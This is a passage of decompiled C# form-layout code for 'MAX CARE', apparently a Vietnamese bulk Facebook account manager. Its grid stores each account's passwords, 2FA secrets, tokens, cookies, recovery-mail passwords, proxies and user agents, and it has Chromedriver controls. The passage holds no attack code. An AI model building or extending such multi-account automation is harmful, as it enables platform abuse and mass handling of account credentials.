            this.B50434B6.Size = new System.Drawing.Size(61, 17);
            this.B50434B6.Text = "Chrome:";
            // 
            // C6021589
            // 
            this.C6021589.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.C6021589.ForeColor = System.Drawing.Color.DarkGreen;
            this.C6021589.Name = "C6021589";
            this.C6021589.Size = new System.Drawing.Size(15, 17);
            this.C6021589.Text = "0";
            // 
            // metroButton1
            // 
            this.metroButton1.Cursor = System.Windows.Forms.Cursors.Hand;
            this.metroButton1.FlatAppearance.BorderColor = System.Drawing.Color.Silver;
            this.metroButton1.FlatAppearance.CheckedBackColor = System.Drawing.Color.Silver;
            this.metroButton1.FlatStyle = System.Windows.Forms.FlatStyle.Flat;
            this.metroButton1.Location = new System.Drawing.Point(1082, 71);
            this.metroButton1.Name = "metroButton1";
            this.metroButton1.Size = new System.Drawing.Size(130, 31);
            this.metroButton1.TabIndex = 7;
            this.metroButton1.Text = "Close Chromedriver";
            this.metroButton1.Click += new System.EventHandler(this.metroButton1_Click);
            // 
            // panel2
            // 
            this.panel2.BorderStyle = System.Windows.Forms.BorderStyle.FixedSingle;
            this.panel2.Controls.Add(this.E2BBBB90);
            this.panel2.Controls.Add(this.CFA08599);
            this.panel2.Controls.Add(this.C994F02F);
            this.panel2.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.panel2.Location = new System.Drawing.Point(147, 71);
            this.panel2.Name = "panel2";
            this.panel2.Size = new System.Drawing.Size(269, 31);
            this.panel2.TabIndex = 10;
            // 
            // E2BBBB90
            // 
            this.E2BBBB90.Anchor = ((System.Windows.Forms.AnchorStyles)((System.Windows.Forms.AnchorStyles.Top | System.Windows.Forms.AnchorStyles.Right)));
            this.E2BBBB90.BackgroundImage = ((System.Drawing.Image)(resources.GetObject("E2BBBB90.BackgroundImage")));
            this.E2BBBB90.BackgroundImageLayout = System.Windows.Forms.ImageLayout.None;
            this.E2BBBB90.Cursor = System.Windows.Forms.Cursors.Hand;
            this.E2BBBB90.FlatAppearance.BorderColor = System.Drawing.Color.Silver;
            this.E2BBBB90.FlatStyle = System.Windows.Forms.FlatStyle.Flat;
            this.E2BBBB90.Location = new System.Drawing.Point(240, 3);
            this.E2BBBB90.Name = "E2BBBB90";
            this.E2BBBB90.Size = new System.Drawing.Size(24, 23);
            this.E2BBBB90.TabIndex = 3;
            this.E2BBBB90.Click += new System.EventHandler(this.EA280D88);
            // 
            // CFA08599
            // 
            this.CFA08599.Cursor = System.Windows.Forms.Cursors.Hand;
            this.CFA08599.DropDownStyle = System.Windows.Forms.ComboBoxStyle.DropDownList;
            this.CFA08599.DropDownWidth = 100;
            this.CFA08599.FormattingEnabled = true;
            this.CFA08599.Location = new System.Drawing.Point(3, 3);
            this.CFA08599.Name = "CFA08599";
            this.CFA08599.Size = new System.Drawing.Size(86, 24);
            this.CFA08599.TabIndex = 0;
            // 
            // C994F02F
            // 
            this.C994F02F.Anchor = ((System.Windows.Forms.AnchorStyles)(((System.Windows.Forms.AnchorStyles.Top | System.Windows.Forms.AnchorStyles.Left) 
            | System.Windows.Forms.AnchorStyles.Right)));
            this.C994F02F.BorderColor = System.Drawing.Color.SeaGreen;
            this.C994F02F.ForeColor = System.Drawing.SystemColors.WindowText;
            this.C994F02F.Location = new System.Drawing.Point(95, 3);
            this.C994F02F.Name = "C994F02F";
            this.C994F02F.Size = new System.Drawing.Size(139, 23);
            this.C994F02F.TabIndex = 1;
            this.C994F02F.KeyDown += new System.Windows.Forms.KeyEventHandler(this.C994F02F_KeyDown);
            // 
            // plQuanLyThuMuc
            // 
            this.plQuanLyThuMuc.BorderStyle = System.Windows.Forms.BorderStyle.FixedSingle;
            this.plQuanLyThuMuc.Controls.Add(this.F3B99CA2);
            this.plQuanLyThuMuc.Controls.Add(this.btnLoadAcc);
            this.plQuanLyThuMuc.Controls.Add(this.label1);
            this.plQuanLyThuMuc.Controls.Add(this.FB165181);
            this.plQuanLyThuMuc.Controls.Add(this.button9);
            this.plQuanLyThuMuc.Controls.Add(this.btnDeleteFile);
            this.plQuanLyThuMuc.Controls.Add(this.label2);
            this.plQuanLyThuMuc.Controls.Add(this.AddFileAccount);
            this.plQuanLyThuMuc.Controls.Add(this.cbbThuMuc);
            this.plQuanLyThuMuc.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.plQuanLyThuMuc.Location = new System.Drawing.Point(422, 71);
            this.plQuanLyThuMuc.Name = "plQuanLyThuMuc";
            this.plQuanLyThuMuc.Size = new System.Drawing.Size(654, 31);
            this.plQuanLyThuMuc.TabIndex = 10;
            // 
            // F3B99CA2
            // 
            this.F3B99CA2.Cursor = System.Windows.Forms.Cursors.Hand;
            this.F3B99CA2.DropDownStyle = System.Windows.Forms.ComboBoxStyle.DropDownList;
            this.F3B99CA2.DropDownWidth = 300;
            this.F3B99CA2.FormattingEnabled = true;
            this.F3B99CA2.ItemHeight = 16;
            this.F3B99CA2.Items.AddRange(new object[] {
            "[Tất cả tình trạng]"});
            this.F3B99CA2.Location = new System.Drawing.Point(268, 3);
            this.F3B99CA2.Name = "F3B99CA2";
            this.F3B99CA2.Size = new System.Drawing.Size(121, 24);
            this.F3B99CA2.TabIndex = 3;
            this.F3B99CA2.SelectedIndexChanged += new System.EventHandler(this.D9149189);
            // 
            // label1
            // 
            this.label1.AutoSize = true;
            this.label1.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.label1.Location = new System.Drawing.Point(-1, 6);
            this.label1.Name = "label1";
            this.label1.Size = new System.Drawing.Size(63, 16);
            this.label1.TabIndex = 0;
            this.label1.Text = "Thư mục:";
            // 
            // button9
            // 
            this.button9.BackColor = System.Drawing.Color.White;
            this.button9.Cursor = System.Windows.Forms.Cursors.Hand;
            this.button9.Font = new System.Drawing.Font("Tahoma", 8.25F, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.button9.Image = ((System.Drawing.Image)(resources.GetObject("button9.Image")));
            this.button9.ImageAlign = System.Drawing.ContentAlignment.MiddleLeft;
            this.button9.Location = new System.Drawing.Point(521, 1);
            this.button9.Name = "button9";
            this.button9.Size = new System.Drawing.Size(130, 27);
            this.button9.TabIndex = 7;
            this.button9.Text = "Nhập tài khoản";
            this.button9.TextAlign = System.Drawing.ContentAlignment.MiddleRight;
            this.button9.UseVisualStyleBackColor = true;
            this.button9.Click += new System.EventHandler(this.A21225AD);
            // 
            // label2
            // 
            this.label2.AutoSize = true;
            this.label2.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.label2.Location = new System.Drawing.Point(232, 5);
            this.label2.Name = "label2";
            this.label2.Size = new System.Drawing.Size(31, 16);
            this.label2.TabIndex = 2;
            this.label2.Text = "Lọc:";
            // 
            // cbbThuMuc
            // 
            this.cbbThuMuc.Cursor = System.Windows.Forms.Cursors.Hand;
            this.cbbThuMuc.DropDownStyle = System.Windows.Forms.ComboBoxStyle.DropDownList;
            this.cbbThuMuc.DropDownWidth = 350;
            this.cbbThuMuc.FormattingEnabled = true;
            this.cbbThuMuc.ItemHeight = 16;
            this.cbbThuMuc.Location = new System.Drawing.Point(63, 3);
            this.cbbThuMuc.Name = "cbbThuMuc";
            this.cbbThuMuc.Size = new System.Drawing.Size(167, 24);
            this.cbbThuMuc.TabIndex = 1;
            this.cbbThuMuc.SelectedIndexChanged += new System.EventHandler(this.B2A6EBAE);
            // 
            // panel1
            // 
            this.panel1.BorderStyle = System.Windows.Forms.BorderStyle.FixedSingle;
            this.panel1.Controls.Add(this.bunifuGradientPanel1);
            this.panel1.Controls.Add(this.plQuanLyThuMuc);
            this.panel1.Controls.Add(this.panel2);
            this.panel1.Controls.Add(this.metroButton1);
            this.panel1.Controls.Add(this.statusStrip1);
            this.panel1.Controls.Add(this.D4A7DE86);
            this.panel1.Controls.Add(this.D7361528);
            this.panel1.Controls.Add(this.E2353C8F);
            this.panel1.Dock = System.Windows.Forms.DockStyle.Fill;
            this.panel1.Location = new System.Drawing.Point(0, 0);
            this.panel1.Name = "panel1";
            this.panel1.Size = new System.Drawing.Size(1224, 610);
            this.panel1.TabIndex = 11;
            // 
            // bunifuGradientPanel1
            // 
            this.bunifuGradientPanel1.Anchor = ((System.Windows.Forms.AnchorStyles)(((System.Windows.Forms.AnchorStyles.Top | System.Windows.Forms.AnchorStyles.Left) 
            | System.Windows.Forms.AnchorStyles.Right)));
            this.bunifuGradientPanel1.BackgroundImage = ((System.Drawing.Image)(resources.GetObject("bunifuGradientPanel1.BackgroundImage")));
            this.bunifuGradientPanel1.BackgroundImageLayout = System.Windows.Forms.ImageLayout.Stretch;
            this.bunifuGradientPanel1.GradientBottomLeft = System.Drawing.Color.RoyalBlue;
            this.bunifuGradientPanel1.GradientBottomRight = System.Drawing.Color.RoyalBlue;
            this.bunifuGradientPanel1.GradientTopLeft = System.Drawing.Color.RoyalBlue;
            this.bunifuGradientPanel1.GradientTopRight = System.Drawing.Color.White;
            this.bunifuGradientPanel1.Location = new System.Drawing.Point(0, 0);
            this.bunifuGradientPanel1.Name = "bunifuGradientPanel1";
            this.bunifuGradientPanel1.Quality = 10;
            this.bunifuGradientPanel1.Size = new System.Drawing.Size(1223, 5);
            this.bunifuGradientPanel1.TabIndex = 12;
            // 
            // statusStrip1
            // 
            this.statusStrip1.BackColor = System.Drawing.SystemColors.Control;
            this.statusStrip1.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.statusStrip1.Items.AddRange(new System.Windows.Forms.ToolStripItem[] {
            this.toolStripStatusLabel1,
            this.D2ABB600,
            this.A787E619,
            this.lblKey,
            this.toolStripStatusLabel8,
            this.txbUid,
            this.lblUser,
            this.D51CD119,
            this.AE18C730,
            this.lblDateExpried,
            this.toolStripStatusLabel4,
            this.lblCountHighline,
            this.toolStripStatusLabel5,
            this.lblCountSelect,
            this.toolStripStatusLabel7,
            this.lblCountTotal,
            this.B50434B6,
            this.C6021589});
            this.statusStrip1.Location = new System.Drawing.Point(0, 586);
            this.statusStrip1.Name = "statusStrip1";
            this.statusStrip1.Size = new System.Drawing.Size(1222, 22);
            this.statusStrip1.SizingGrip = false;
            this.statusStrip1.TabIndex = 9;
            this.statusStrip1.Text = "statusStrip1";
            this.statusStrip1.ItemClicked += new System.Windows.Forms.ToolStripItemClickedEventHandler(this.DD14212A);
            // 
            // E2353C8F
            // 
            this.E2353C8F.AllowUserToAddRows = false;
            this.E2353C8F.AllowUserToDeleteRows = false;
            this.E2353C8F.AllowUserToResizeRows = false;
            this.E2353C8F.Anchor = ((System.Windows.Forms.AnchorStyles)((((System.Windows.Forms.AnchorStyles.Top | System.Windows.Forms.AnchorStyles.Bottom) 
            | System.Windows.Forms.AnchorStyles.Left) 
            | System.Windows.Forms.AnchorStyles.Right)));
            this.E2353C8F.BackgroundColor = System.Drawing.SystemColors.ButtonHighlight;
            this.E2353C8F.ClipboardCopyMode = System.Windows.Forms.DataGridViewClipboardCopyMode.Disable;
            dataGridViewCellStyle1.Alignment = System.Windows.Forms.DataGridViewContentAlignment.MiddleLeft;
            dataGridViewCellStyle1.BackColor = System.Drawing.SystemColors.Control;
            dataGridViewCellStyle1.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            dataGridViewCellStyle1.ForeColor = System.Drawing.SystemColors.WindowText;
            dataGridViewCellStyle1.SelectionBackColor = System.Drawing.Color.Teal;
            dataGridViewCellStyle1.SelectionForeColor = System.Drawing.SystemColors.HighlightText;
            dataGridViewCellStyle1.WrapMode = System.Windows.Forms.DataGridViewTriState.True;
            this.E2353C8F.ColumnHeadersDefaultCellStyle = dataGridViewCellStyle1;
            this.E2353C8F.ColumnHeadersHeightSizeMode = System.Windows.Forms.DataGridViewColumnHeadersHeightSizeMode.AutoSize;
            this.E2353C8F.Columns.AddRange(new System.Windows.Forms.DataGridViewColumn[] {
            this.cChose,
            this.cStt,
            this.cId,
            this.cUid,
            this.cPassword,
            this.cFa2,
            this.cToken,
            this.cCookies,
            this.cEmail,
            this.cEmail2,
            this.cPassMail,
            this.cMailRecovery,
            this.cPassMailRecovery,
            this.cPhone,
            this.cName,
            this.cFollow,
            this.cFriend,
            this.cGroup,
            this.cPage,
            this.cPagePro5,
            this.cBirthday,
            this.cGender,
            this.cOAuth2,
            this.cUseragent,
            this.cProxy,
            this.cDateCreateAcc,
            this.cAvatar,
            this.cProfile,
            this.cThuMuc,
            this.cInteractEnd,
            this.cInfo,
            this.cGhiChu,
            this.cStatus282,
            this.cLocation,
            this.cHometown,
            this.cCurrentCity,
            this.cDating,
            this.cAds,
            this.cBM,
            this.cWallPosts,
            this.cFbBlock,
            this.cJob,
            this.cKichBan,
            this.cStatus});
            this.E2353C8F.ContextMenuStrip = this.D51628AA;
            this.E2353C8F.EditMode = System.Windows.Forms.DataGridViewEditMode.EditProgrammatically;
            this.E2353C8F.Location = new System.Drawing.Point(8, 108);
            this.E2353C8F.Name = "E2353C8F";
            this.E2353C8F.RowHeadersVisible = false;
            dataGridViewCellStyle11.Font = new System.Drawing.Font("Tahoma", 8.25F, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.E2353C8F.RowsDefaultCellStyle = dataGridViewCellStyle11;
            this.E2353C8F.SelectionMode = System.Windows.Forms.DataGridViewSelectionMode.FullRowSelect;
            this.E2353C8F.Size = new System.Drawing.Size(1204, 475);
            this.E2353C8F.TabIndex = 0;
            this.E2353C8F.CellClick += new System.Windows.Forms.DataGridViewCellEventHandler(this.E2353C8F_CellClick);
            this.E2353C8F.CellDoubleClick += new System.Windows.Forms.DataGridViewCellEventHandler(this.AB159831);
            this.E2353C8F.CellValueChanged += new System.Windows.Forms.DataGridViewCellEventHandler(this.B3B334B1);
            this.E2353C8F.SelectionChanged += new System.EventHandler(this.C2BE6EB3);
            this.E2353C8F.SortCompare += new System.Windows.Forms.DataGridViewSortCompareEventHandler(this.FE8B1A85);
            this.E2353C8F.KeyDown += new System.Windows.Forms.KeyEventHandler(this.E2353C8F_KeyDown);
            // 
            // cChose
            // 
            this.cChose.HeaderText = "Chọn";
            this.cChose.Name = "cChose";
            this.cChose.SortMode = System.Windows.Forms.DataGridViewColumnSortMode.Automatic;
            this.cChose.Width = 40;
            // 
            // cStt
            // 
            dataGridViewCellStyle9.Alignment = System.Windows.Forms.DataGridViewContentAlignment.MiddleCenter;
            this.cStt.DefaultCellStyle = dataGridViewCellStyle9;
            this.cStt.HeaderText = "STT";
            this.cStt.Name = "cStt";
            this.cStt.Width = 35;
            // 
            // cId
            // 
            this.cId.HeaderText = "Id";
            this.cId.Name = "cId";
            this.cId.Visible = false;
            this.cId.Width = 90;
            // 
            // cUid
            // 
            this.cUid.HeaderText = "UID";
            this.cUid.Name = "cUid";
            this.cUid.Width = 80;
            // 
            // cPassword
            // 
            this.cPassword.HeaderText = "Mật khẩu";
            this.cPassword.Name = "cPassword";
            this.cPassword.Visible = false;
            this.cPassword.Width = 85;
            // 
            // cFa2
            // 
            this.cFa2.HeaderText = "2FA";
            this.cFa2.Name = "cFa2";
            this.cFa2.Width = 80;
            // 
            // cToken
            // 
            this.cToken.HeaderText = "Token";
            this.cToken.Name = "cToken";
            this.cToken.Width = 70;
            // 
            // cCookies
            // 
            this.cCookies.HeaderText = "Cookie";
            this.cCookies.Name = "cCookies";
            this.cCookies.Width = 70;
            // 
            // cEmail
            // 
            this.cEmail.HeaderText = "Email";
            this.cEmail.Name = "cEmail";
            this.cEmail.Width = 60;
            // 
            // cEmail2
            // 
            this.cEmail2.HeaderText = "Email full";
            this.cEmail2.Name = "cEmail2";
            // 
            // cPassMail
            // 
            this.cPassMail.HeaderText = "Mật khẩu mail";
            this.cPassMail.Name = "cPassMail";
            this.cPassMail.Visible = false;
            this.cPassMail.Width = 120;
            // 
            // cMailRecovery
            // 
            this.cMailRecovery.HeaderText = "Email khôi phục";
            this.cMailRecovery.Name = "cMailRecovery";
            this.cMailRecovery.Visible = false;
            this.cMailRecovery.Width = 125;
            // 
            // cPassMailRecovery
            // 
            this.cPassMailRecovery.HeaderText = "Pass mail khôi phục";
            this.cPassMailRecovery.Name = "cPassMailRecovery";
            this.cPassMailRecovery.Visible = false;
            this.cPassMailRecovery.Width = 150;
            // 
            // cPhone
            // 
            this.cPhone.HeaderText = "Phone";
            this.cPhone.Name = "cPhone";
            this.cPhone.Visible = false;
            this.cPhone.Width = 90;
            // 
            // cName
            // 
            this.cName.HeaderText = "Tên";
            this.cName.Name = "cName";
            this.cName.Width = 70;
            // 
            // cFollow
            // 
            this.cFollow.HeaderText = "Theo dõi";
            this.cFollow.Name = "cFollow";
            this.cFollow.Visible = false;
            this.cFollow.Width = 85;
            // 
            // cFriend
            // 
            this.cFriend.HeaderText = "Bạn bè";
            this.cFriend.Name = "cFriend";
            this.cFriend.Width = 75;
            // 
            // cGroup
            // 
            this.cGroup.HeaderText = "Nhóm";
            this.cGroup.Name = "cGroup";
            this.cGroup.Visible = false;
            this.cGroup.Width = 60;
            // 
            // cPage
            // 
            this.cPage.HeaderText = "Page";
            this.cPage.Name = "cPage";
            this.cPage.Visible = false;
            this.cPage.Width = 60;
            // 
            // cPagePro5
            // 
            this.cPagePro5.HeaderText = "Page pro5";
            this.cPagePro5.Name = "cPagePro5";
            this.cPagePro5.Visible = false;
            // 
            // cBirthday
            // 
            this.cBirthday.HeaderText = "Ngày sinh";
            this.cBirthday.Name = "cBirthday";
            this.cBirthday.Width = 90;
            // 
            // cGender
            // 
            this.cGender.HeaderText = "Giới Tính";
            this.cGender.Name = "cGender";
            this.cGender.Width = 82;
            // 
            // cOAuth2
            // 
            this.cOAuth2.HeaderText = "OAuth2";
            this.cOAuth2.Name = "cOAuth2";
            this.cOAuth2.Visible = false;
            this.cOAuth2.Width = 70;
            // 
            // cUseragent
            // 
            this.cUseragent.HeaderText = "Useragent";
            this.cUseragent.Name = "cUseragent";
            this.cUseragent.Visible = false;
            this.cUseragent.Width = 70;
            // 
            // cProxy
            // 
            this.cProxy.HeaderText = "Proxy";
            this.cProxy.Name = "cProxy";
            this.cProxy.Visible = false;
            this.cProxy.Width = 55;
            // 
            // cDateCreateAcc
            // 
            this.cDateCreateAcc.HeaderText = "Ngày tạo";
            this.cDateCreateAcc.Name = "cDateCreateAcc";
            this.cDateCreateAcc.Visible = false;
            this.cDateCreateAcc.Width = 85;
            // 
            // cAvatar
            // 
            this.cAvatar.HeaderText = "Avatar";
            this.cAvatar.Name = "cAvatar";
            this.cAvatar.Visible = false;
            this.cAvatar.Width = 50;
            // 
            // cProfile
            // 
            this.cProfile.HeaderText = "Profile";
            this.cProfile.Name = "cProfile";
            this.cProfile.Visible = false;
            this.cProfile.Width = 50;
            // 
            // cThuMuc
            // 
            this.cThuMuc.HeaderText = "Thư mục";
            this.cThuMuc.Name = "cThuMuc";
            this.cThuMuc.Visible = false;
            // 
            // cInteractEnd
            // 
            this.cInteractEnd.HeaderText = "Lần tương tác cuối";
            this.cInteractEnd.Name = "cInteractEnd";
            this.cInteractEnd.Visible = false;
            this.cInteractEnd.Width = 160;
            // 
            // cInfo
            // 
            this.cInfo.AutoSizeMode = System.Windows.Forms.DataGridViewAutoSizeColumnMode.None;
            this.cInfo.HeaderText = "Tình Trạng";
            this.cInfo.Name = "cInfo";
            this.cInfo.Visible = false;
            // 
            // cGhiChu
            // 
            this.cGhiChu.HeaderText = "Ghi Chú";
            this.cGhiChu.Name = "cGhiChu";
            this.cGhiChu.Visible = false;
            this.cGhiChu.Width = 90;
            // 
            // cStatus282
            // 
            this.cStatus282.HeaderText = "Status 282";
            this.cStatus282.Name = "cStatus282";
            this.cStatus282.Visible = false;
            // 
            // cLocation
            // 
            this.cLocation.HeaderText = "Location";
            this.cLocation.Name = "cLocation";
            this.cLocation.Visible = false;
            this.cLocation.Width = 80;
            // 
            // cHometown
            // 
            this.cHometown.HeaderText = "Hometown";
            this.cHometown.Name = "cHometown";
            this.cHometown.Visible = false;
            this.cHometown.Width = 90;
            // 
            // cCurrentCity
            // 
            this.cCurrentCity.HeaderText = "Current City";
            this.cCurrentCity.Name = "cCurrentCity";
            this.cCurrentCity.Visible = false;
            // 
            // cDating
            // 
            this.cDating.HeaderText = "Dating";
            this.cDating.Name = "cDating";
            this.cDating.Visible = false;
            // 
            // cAds
            // 
            this.cAds.HeaderText = "Ads";
            this.cAds.Name = "cAds";
            this.cAds.Visible = false;
            // 
            // cBM
            // 
            this.cBM.HeaderText = "BM";
            this.cBM.Name = "cBM";
            this.cBM.Visible = false;
            // 
            // cWallPosts
            // 
            this.cWallPosts.HeaderText = "Wall Posts";
            this.cWallPosts.Name = "cWallPosts";
            this.cWallPosts.Visible = false;
            // 
            // cFbBlock
            // 
            this.cFbBlock.HeaderText = "Fb Block";
            this.cFbBlock.Name = "cFbBlock";
            this.cFbBlock.Width = 80;
            // 
            // cJob
            // 
            this.cJob.HeaderText = "Job";
            this.cJob.Name = "cJob";
            this.cJob.Visible = false;
            // 
            // cKichBan
            // 
            this.cKichBan.HeaderText = "Kịch bản";
            this.cKichBan.Name = "cKichBan";
            this.cKichBan.Visible = false;
            this.cKichBan.Width = 80;
            // 
            // cStatus
            // 
            this.cStatus.AutoSizeMode = System.Windows.Forms.DataGridViewAutoSizeColumnMode.Fill;
            this.cStatus.HeaderText = "Trạng Thái";
            this.cStatus.MinimumWidth = 200;
            this.cStatus.Name = "cStatus";
            // 
            // timer_0
            // 
            this.timer_0.Tick += new System.EventHandler(this.D50C5DBA);
            // 
            // button1
            // 
            this.button1.BackColor = System.Drawing.Color.CornflowerBlue;
            this.button1.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.button1.Location = new System.Drawing.Point(923, 2);
            this.button1.Name = "button1";
            this.button1.Size = new System.Drawing.Size(151, 26);
            this.button1.TabIndex = 14;
            this.button1.Text = "Admin MinMinTool";
            this.button1.UseVisualStyleBackColor = false;
            this.button1.Click += new System.EventHandler(this.button1_Click);
            // 
            // fMain
            // 
            this.AutoScaleMode = System.Windows.Forms.AutoScaleMode.None;
            this.BackColor = System.Drawing.Color.White;
            this.ClientSize = new System.Drawing.Size(1224, 610);
            this.Controls.Add(this.DA036314);
            this.Controls.Add(this.B509E091);
            this.Controls.Add(this.panel1);
            this.DoubleBuffered = true;
            this.Font = new System.Drawing.Font("Tahoma", 9.75F, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, ((byte)(0)));
            this.FormBorderStyle = System.Windows.Forms.FormBorderStyle.None;
            this.Icon = ((System.Drawing.Icon)(resources.GetObject("$this.Icon")));
            this.MainMenuStrip = this.B509E091;
            this.Name = "fMain";
            this.StartPosition = System.Windows.Forms.FormStartPosition.CenterScreen;
            this.Text = "MAX CARE";
            this.D51628AA.ResumeLayout(false);
            this.D7361528.ResumeLayout(false);
            this.D7361528.PerformLayout();
            ((System.ComponentModel.ISupportInitialize)(this.picLanguage)).EndInit();
            ((System.ComponentModel.ISupportInitialize)(this.pictureBox1)).EndInit();
            this.B509E091.ResumeLayout(false);
            this.B509E091.PerformLayout();
            this.DA036314.ResumeLayout(false);
            this.panel2.ResumeLayout(false);
            this.panel2.PerformLayout();
            this.plQuanLyThuMuc.ResumeLayout(false);
            this.plQuanLyThuMuc.PerformLayout();
            this.panel1.ResumeLayout(false);
            this.panel1.PerformLayout();
            this.statusStrip1.ResumeLayout(false);
            this.statusStrip1.PerformLayout();
            ((System.ComponentModel.ISupportInitialize)(this.E2353C8F)).EndInit();
            this.ResumeLayout(false);

	}

	[CompilerGenerated]
	private void method_157()
	{
		if (DA036314.Visible)
		{
			DA036314.Visible = false;
		}
	}

    private void linkLabel1_LinkClicked(object sender, LinkLabelLinkClickedEventArgs e)
    {

    }

    private void button1_Click(object sender, EventArgs e)
    {
        string url = "";
        try
        {
            Process.Start(new ProcessStartInfo
            {
                FileName = "chrome.exe",
                Arguments = url,
                UseShellExecute = true
            });
        }
        catch (Exception ex)
        {
            MessageBox.Show("Không thể mở Chrome: " + ex.Message);
        }
    }
}
